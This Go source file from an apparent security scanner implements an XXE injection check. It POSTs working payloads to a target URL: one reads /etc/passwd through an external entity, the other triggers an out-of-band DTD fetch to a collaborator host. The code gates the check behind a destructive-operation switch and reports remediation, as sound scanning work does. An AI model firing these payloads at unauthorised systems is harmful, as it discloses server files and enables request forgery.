package checks

import (
	"context"
	"errors"
	"fmt"
	"regexp"

	"github.com/cntunglam/rat/internal/finding"
	"github.com/cntunglam/rat/internal/httpengine"
	"github.com/cntunglam/rat/internal/oast"
)

// CheckXXE probes rawURL for XML external entity (XXE) injection by POSTing
// crafted XML bodies. It is ALWAYS MUTATING and destructive-capable: callers
// must only reach it behind the allow_destructive kill-switch AND an approved
// mutating xxe plan item (the dispatch gate in internal/agent enforces both;
// plan.Classify keeps every xxe item mutating).
//
// Two deterministic proof families, each in one POST:
//
//   - in-band file resolution: an external entity referencing
//     file:///etc/passwd; proof = the response contains a resolved
//     system-file content pattern (root:…:0:0: etc.) that is ABSENT from the
//     request — the parser read the file and rendered it back.
//   - out-of-band DTD fetch (only with a collaborator): a parameter entity
//     whose external DTD URL carries a unique collaborator marker; proof =
//     the collaborator records a DNS or HTTP interaction for that marker.
//     The payload is built exclusively through newOOBPayload, so an
//     internal/link-local/metadata address is never emitted.
//
// A wait window elapsing with no interaction and no in-band pattern is NO
// signal (zero Finding, nil error); a collaborator transport failure is an
// error (fail-closed). accountID selects the acting identity exactly as in the
// other injection oracles (empty = anonymous); an auth failure on the FIRST
// probe is returned wrapped as httpengine.ErrAuthFailed for the dispatch-level
// primary-account retry.
func CheckXXE(ctx context.Context, eng *httpengine.Engine, col oast.Collaborator, rawURL, accountID string) (finding.Finding, error) {
	send := func(xmlBody string) (finding.Evidence, bool, error) {
		req := httpengine.Request{
			Method:  "POST",
			URL:     rawURL,
			Headers: map[string]string{"Content-Type": "application/xml"},
			Body:    xmlBody,
		}
		ev, err := injectDo(ctx, eng, accountID, req)
		if err != nil {
			if errors.Is(err, httpengine.ErrAuthFailed) {
				return ev, false, nil
			}
			return ev, false, fmt.Errorf("xxe probe on %s: %w", rawURL, err)
		}
		return ev, true, nil
	}

	// Family 1 — in-band file resolution. An auth failure on this FIRST probe
	// surfaces wrapped as httpengine.ErrAuthFailed for the dispatch-level
	// primary-account retry.
	inBand := xxeInBandPayload()
	ev, ok, err := send(inBand)
	if err != nil {
		return finding.Finding{}, err
	}
	if !ok {
		return finding.Finding{}, fmt.Errorf("xxe probe on %s failed authentication: %w", rawURL, httpengine.ErrAuthFailed)
	}
	if pat, resolved := xxeResolvedFilePattern(ev.Response.Body, inBand); resolved {
		ev.Note = appendNote(ev.Note, fmt.Sprintf(
			"the XML parser resolved the injected file:// external entity: the response carries %s content that is absent from the request", pat))
		f := xxeFinding(rawURL, ev, "the in-band file:// entity resolved a system file into the response")
		noteAccountIdentity(&f, accountID)
		return f, nil
	}

	// Family 2 — out-of-band parameter-entity DTD fetch (needs a collaborator;
	// without one the check degrades to the in-band family only).
	if col != nil {
		p, perr := newOOBPayload(col)
		if perr != nil {
			return finding.Finding{}, perr
		}
		oobBody := xxeOOBPayload(p.url)
		ev, ok, err := send(oobBody)
		if err != nil {
			return finding.Finding{}, err
		}
		if ok {
			hit, herr := col.WaitForHits(ctx, []string{p.marker})
			if herr != nil && !errors.Is(herr, oast.ErrTimeout) {
				return finding.Finding{}, fmt.Errorf("collaborator wait on %s: %w", rawURL, herr)
			}
			if herr == nil {
				ev.Note = appendNote(ev.Note, fmt.Sprintf(
					"the XML parser fetched the injected parameter-entity DTD from the collaborator: a %s interaction was recorded for marker %s (%s)",
					hit.Type, hit.Marker, hit.Detail))
				f := xxeFinding(rawURL, ev, fmt.Sprintf("the out-of-band parameter-entity DTD fetch hit the collaborator (%s interaction)", hit.Type))
				noteAccountIdentity(&f, accountID)
				return f, nil
			}
		}
	}
	return finding.Finding{}, nil
}

// xxeFilePatterns are the resolved system-file content patterns proving an
// in-band XXE read. Each must appear in the RESPONSE while being ABSENT from
// the request (xxeResolvedFilePattern enforces both sides).
var xxeFilePatterns = []*regexp.Regexp{
	regexp.MustCompile(`\broot:[^:\n]*:0:0:`),            // /etc/passwd
	regexp.MustCompile(`\bdaemon:[^:\n]*:0:0:`),          // /etc/passwd
	regexp.MustCompile(`(?i);\s*for 16-bit app support`), // windows/win.ini
}

// xxeInBandPayload is the file:// external-entity probe. The DOCTYPE name
// carries no marker: the proof pattern (a resolved passwd line) cannot occur
// in the request by construction, and xxeResolvedFilePattern asserts that.
func xxeInBandPayload() string {
	return `<?xml version="1.0" encoding="UTF-8"?>` + "\n" +
		`<!DOCTYPE rat [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>` + "\n" +
		`<rat>&xxe;</rat>`
}

// xxeOOBPayload is the parameter-entity external-DTD probe: a vulnerable
// parser fetches the collaborator URL (a DNS or HTTP interaction proves it).
func xxeOOBPayload(dtdURL string) string {
	return `<?xml version="1.0" encoding="UTF-8"?>` + "\n" +
		`<!DOCTYPE rat [<!ENTITY % xxe SYSTEM "` + dtdURL + `">%xxe;]>` + "\n" +
		`<rat>1</rat>`
}

// xxeResolvedFilePattern reports whether body contains one of the system-file
// patterns AND that pattern text is absent from the request body (the second
// half of the zero-FP rule: the proof content must be resolved, not reflected
// input). It returns the matched pattern's description.
func xxeResolvedFilePattern(body, request string) (string, bool) {
	patterns := []string{"/etc/passwd content (root:…:0:0:)", "/etc/passwd content (daemon:…:0:0:)", "windows/win.ini content"}
	for i, re := range xxeFilePatterns {
		if re.MatchString(body) && !re.MatchString(request) {
			return patterns[i], true
		}
	}
	return "", false
}

func xxeFinding(rawURL string, ev finding.Evidence, proof string) finding.Finding {
	return finding.Finding{
		Title:       "XML external entity (XXE) injection",
		Class:       ClassXXE,
		Severity:    "high",
		Endpoint:    rawURL,
		Consequence: fmt.Sprintf("The endpoint's XML parser resolves attacker-supplied external entities (%s), so an attacker can read local files from the server, perform request forgery from it, and in some parsers exhaust resources or execute code.", proof),
		Remediation: "Disable DTD and external-entity processing in every XML parser (e.g. disallow-doctype-decl / setFeature external-general-entities=false), or use a data format that cannot carry entities (JSON). Validate and sanitize XML input schema-first.",
		Evidence:    []finding.Evidence{ev},
		Unverified:  false, // backed by the deterministic in-band pattern / collaborator oracle
	}
}
